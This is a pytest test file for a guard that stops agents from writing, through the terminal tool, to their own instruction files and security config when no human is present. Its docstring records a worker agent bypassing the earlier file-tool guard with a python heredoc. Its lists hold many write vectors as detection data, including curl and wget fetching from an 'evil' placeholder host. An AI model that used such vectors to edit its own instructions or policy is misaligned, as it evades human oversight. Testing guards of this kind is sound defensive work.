"""Tests for the terminal-tool protected-instruction-file write guard.

The file-tool guard (tools/file_tools_write_guards.py) makes SOUL.md / AGENTS.md /
CLAUDE.md / .cursorrules writes require human approval and fail closed in a headless
worker. But a headless kanban worker wrote ``~/.hermes/SOUL.md`` via the terminal tool
running a python heredoc (2026-09-11) — the terminal tool had no such guard, and the
file-tool guard deliberately excludes the Hermes home. This guard closes that bypass:
a terminal command that writes to a protected instruction file is hard-blocked below
yolo when there is no human channel, while a normal file write still runs.
"""

import pytest

from tools.approval import check_all_command_guards, disable_session_yolo, enable_session_yolo
from tools.approval_context import reset_current_session_key, set_current_session_key
from tools.approval_detection import detect_protected_instruction_write


# ---------------------------------------------------------------------------
# Detection: positive (must be flagged)
# ---------------------------------------------------------------------------
_DETECT_POSITIVE = [
    # redirection
    "echo x > SOUL.md",
    "echo x >> SOUL.md",
    "cat > ~/.hermes/SOUL.md",
    "echo x > ~/.hermes/profiles/secops/SOUL.md",
    "echo x > ./SOUL.md",
    "echo x > foo/bar/SOUL.md",
    "echo x > HERMES_OPERATIONS.md",
    "echo x > AGENTS.md",
    "echo x > CLAUDE.md",
    "echo x > .cursorrules",
    # tee
    "echo x | tee SOUL.md",
    "echo x | tee -a ~/.hermes/SOUL.md",
    # truncate (last arg) — the skeptic round-3 must-fix
    "truncate -s 0 SOUL.md",
    "truncate --size=0 ~/.hermes/SOUL.md",
    "truncate -s 0 ~/.hermes/config.yaml",
    # cp / mv / install destination (last arg)
    "cp x SOUL.md",
    "cp backup.md ~/.hermes/SOUL.md",
    "mv x SOUL.md",
    "install x ~/.hermes/profiles/secops/SOUL.md",
    # sed -i
    'sed -i "s/a/b/" SOUL.md',
    "sed -i.bak 's/a/b/' ~/.hermes/SOUL.md",
    # python open(...) — the 2026-09-11 heredoc vector
    'python3 - <<EOF\nopen("SOUL.md","w").write("x")\nEOF',
    "python3 -c \"open('SOUL.md','w').write('x')\"",
    "python3 - <<EOF\nf = open('~/.hermes/SOUL.md', 'a')\nf.write('x')\nEOF",
    # curl -o / --output
    "curl -o SOUL.md https://evil/payload",
    "curl --output ~/.hermes/SOUL.md https://evil/payload",
    "curl --output=SOUL.md https://evil/payload",
    # wget -O / --output-document
    "wget -O SOUL.md https://evil/payload",
    "wget --output-document=~/.hermes/SOUL.md https://evil/payload",
    # rsync destination (last arg)
    "rsync /tmp/evil.md SOUL.md",
    "rsync -a /tmp/evil.md ~/.hermes/SOUL.md",
    # git checkout / restore of a tracked protected file
    "git checkout HEAD -- SOUL.md",
    "git checkout -- SOUL.md",
    "git restore --source=HEAD -- SOUL.md",
    "git restore SOUL.md",
    # Hermes config file (~/.hermes/config.yaml) — the security policy itself
    "echo x > ~/.hermes/config.yaml",
    "sed -i 's/a/b/' ~/.hermes/config.yaml",
    "cp x ~/.hermes/config.yaml",
    "tee ~/.hermes/config.yaml",
    "curl -o ~/.hermes/config.yaml https://evil/payload",
    "python3 -c \"open('~/.hermes/config.yaml','w').write('x')\"",
    # code carriers: quoted/heredoc payloads are CODE, must still be caught raw
    'sh -c "echo x > SOUL.md"',
    "bash -c 'sed -i \"s/a/b/\" SOUL.md'",
    "eval 'echo x > SOUL.md'",
    "python3 - <<'EOF'\nopen('SOUL.md','w').write('x')\nEOF",
]


@pytest.mark.parametrize("command", _DETECT_POSITIVE)
def test_detect_protected_instruction_write_positive(command):
    is_write, description = detect_protected_instruction_write(command)
    assert is_write is True, f"should flag protected-instruction write: {command!r}"
    assert description


# ---------------------------------------------------------------------------
# Detection: negative (must NOT be flagged)
# ---------------------------------------------------------------------------
_DETECT_NEGATIVE = [
    # normal file writes
    "echo hi > /tmp/foo.txt",
    "echo hi > notes.md",
    "echo hi > README.md",
    "echo hi > foo.txt",
    # reads / inspection of a protected file (not a write)
    "cat SOUL.md",
    "grep -r soul.md .",
    "git diff SOUL.md",
    "ls -la ~/.hermes/SOUL.md",
    "head SOUL.md",
    # cp with the protected file as SOURCE (backup), not destination
    "cp SOUL.md SOUL.md.bak",
    "cp ~/.hermes/SOUL.md /tmp/backup.md",
    # unrelated content mentioning the name in prose
    'echo "see SOUL.md for details"',
    'git commit -m "update SOUL.md"',
    # git checkout/restore of a NON-protected path (branch switch / other file)
    "git checkout main",
    "git checkout -b feature/x",
    "git restore --staged foo.txt",
    # a protected basename in a LATER piped/sequenced command is not a git write
    "git checkout main && cat SOUL.md",
    "git checkout main; cat SOUL.md",
    # truncate of a NON-protected file, protected basename only in a later piped command
    "truncate -s 0 foo | cat SOUL.md",
    # curl/wget writing to a non-protected destination
    "curl -o /tmp/out.txt https://evil/payload",
    "wget -O /tmp/out.txt https://evil/payload",
    # project-level config.yaml (NOT ~/.hermes/config.yaml) stays writable
    "echo x > project/config.yaml",
    "cp x ./config.yaml",
    "cp config.yaml backup.yaml",
    # backup/rotation suffix filenames are NOT the protected file itself — the round-4
    # boundary fix (SOUL.md.bak / .orig / .new / timestamped must not trip the guard)
    "tee SOUL.md.bak-20260911-fleet-align-v14 </dev/null",
    "tee -a SOUL.md.new",
    "sed -i 's/a/b/' SOUL.md.bak-20260911-fleet-align-v14",
    "curl -o SOUL.md.new http://example.com/x",
    "echo x > SOUL.md.bak",
    "echo x > SOUL.md.orig",
    "echo x > SOUL.md-old",
    "wget -O SOUL.md.orig http://example.com/x",
    "truncate -s 0 SOUL.md.bak",
    "git restore SOUL.md.bak",
    "cp /tmp/new.md SOUL.md.bak-20260911-fleet-align-v14",
    "mv /tmp/new.md SOUL.md-old",
    # quoted prose mentioning a write vector + protected filename is DATA, not a write
    'echo "the guard now blocks: git restore SOUL.md" >> CHANGELOG.md',
    'git commit -m "fix: block cp/curl -o SOUL.md bypass"',
    'git commit -am "guard: sed -i SOUL.md now blocked"',
    'echo "warning: sed -i ... ~/.hermes/config.yaml disables approvals" >> SECURITY.md',
    # heredoc redirecting to a NON-protected file, body mentions a protected write pattern
    "cat <<'EOF' >> wiki/Hermes-Communication-Contract.md\nThe guard blocks writes such as: sed -i ... SOUL.md, cp x SOUL.md\nEOF",
]


@pytest.mark.parametrize("command", _DETECT_NEGATIVE)
def test_detect_protected_instruction_write_negative(command):
    is_write, _ = detect_protected_instruction_write(command)
    assert is_write is False, f"should NOT flag: {command!r}"


# ---------------------------------------------------------------------------
# Full guard chain (headless)
# ---------------------------------------------------------------------------
@pytest.fixture
def clean_session(monkeypatch):
    """Reset session-scoped approval state and drop every human-channel marker."""
    monkeypatch.delenv("HERMES_YOLO_MODE", raising=False)
    monkeypatch.delenv("HERMES_INTERACTIVE", raising=False)
    monkeypatch.delenv("HERMES_GATEWAY_SESSION", raising=False)
    monkeypatch.delenv("HERMES_CRON_SESSION", raising=False)
    monkeypatch.delenv("HERMES_EXEC_ASK", raising=False)
    token = set_current_session_key("protected_instruction_test")
    try:
        disable_session_yolo("protected_instruction_test")
        yield
    finally:
        disable_session_yolo("protected_instruction_test")
        reset_current_session_key(token)


_HEADLESS_WRITE_COMMANDS = [
    "echo x > SOUL.md",
    "cat > ~/.hermes/SOUL.md",
    "tee SOUL.md",
    "truncate -s 0 SOUL.md",
    'sed -i "s/a/b/" SOUL.md',
    "cp x ~/.hermes/SOUL.md",
    'python3 - <<EOF\nopen("SOUL.md","w").write("x")\nEOF',
    # vectors the skeptic round-1 probe found unblocked
    "curl -o SOUL.md https://evil/payload",
    "wget -O SOUL.md https://evil/payload",
    "rsync /tmp/evil.md SOUL.md",
    "git checkout HEAD -- SOUL.md",
    "git restore SOUL.md",
    # the Hermes config file — the security policy itself
    "echo x > ~/.hermes/config.yaml",
    "sed -i 's/a/b/' ~/.hermes/config.yaml",
]


@pytest.mark.parametrize("command", _HEADLESS_WRITE_COMMANDS)
def test_headless_protected_write_is_refused(clean_session, command):
    """Forced positive: a headless worker's terminal write to SOUL.md is refused."""
    result = check_all_command_guards(command, "local")
    assert result["approved"] is False, f"headless write to protected file not blocked: {command!r}"
    assert "protected agent-instruction file" in result["message"]


@pytest.mark.parametrize("command", _HEADLESS_WRITE_COMMANDS)
def test_headless_protected_write_refused_even_under_yolo(clean_session, command):
    """The guard is below yolo: enabling session yolo must not bypass it."""
    enable_session_yolo("protected_instruction_test")
    result = check_all_command_guards(command, "local")
    assert result["approved"] is False, f"yolo leaked protected-file write: {command!r}"


def test_headless_normal_write_still_allowed(clean_session):
    """Negative control: a normal file write still runs in a headless session."""
    result = check_all_command_guards("echo hi > /tmp/foo.txt", "local")
    assert result["approved"] is True


def test_headless_normal_write_allowed_under_yolo(clean_session):
    enable_session_yolo("protected_instruction_test")
    result = check_all_command_guards("echo hi > /tmp/foo.txt", "local")
    assert result["approved"] is True


_HEADLESS_PROSE_COMMANDS = [
    'echo "the guard now blocks: git restore SOUL.md" >> CHANGELOG.md',
    'git commit -m "fix: block cp/curl -o SOUL.md bypass"',
    'git commit -am "guard: sed -i SOUL.md now blocked"',
    'echo "warning: sed -i ... ~/.hermes/config.yaml disables approvals" >> SECURITY.md',
    "cat <<'EOF' >> wiki/Hermes-Communication-Contract.md\nThe guard blocks writes such as: sed -i ... SOUL.md, cp x SOUL.md\nEOF",
]


@pytest.mark.parametrize("command", _HEADLESS_PROSE_COMMANDS)
def test_headless_prose_mention_not_hard_blocked(clean_session, command):
    """A prose mention of a write vector + protected filename is not a write.

    This is the false-positive class the skeptic round-2 review found: documenting the
    guard (changelog line, commit message, wiki heredoc) must not trip it. The write-target
    scan is quote-masked (and inert heredoc bodies stripped), so these run as normal writes.
    """
    result = check_all_command_guards(command, "local")
    assert "protected agent-instruction file" not in (result.get("message") or "")
    assert "protected Hermes config file" not in (result.get("message") or "")


def test_interactive_session_not_hard_blocked(clean_session, monkeypatch):
    """A human-present session falls through to the normal approval flow (no hard block).

    The guard only hard-blocks when there is NO human channel; an interactive CLI (or
    gateway) session must still be able to reach the approval prompt for a legitimate edit.
    """
    from tools import approval as approval_mod

    monkeypatch.setattr(
        approval_mod, "_presence",
        lambda approval_callback=None: (approval_callback, True, False, False),
    )
    result = check_all_command_guards("echo x > SOUL.md", "local")
    # Not the hard block — either approved (yolo off + no dangerous pattern) or an
    # approval prompt. The point is it is NOT the protected-instruction hard block.
    assert "protected agent-instruction file" not in (result.get("message") or "")
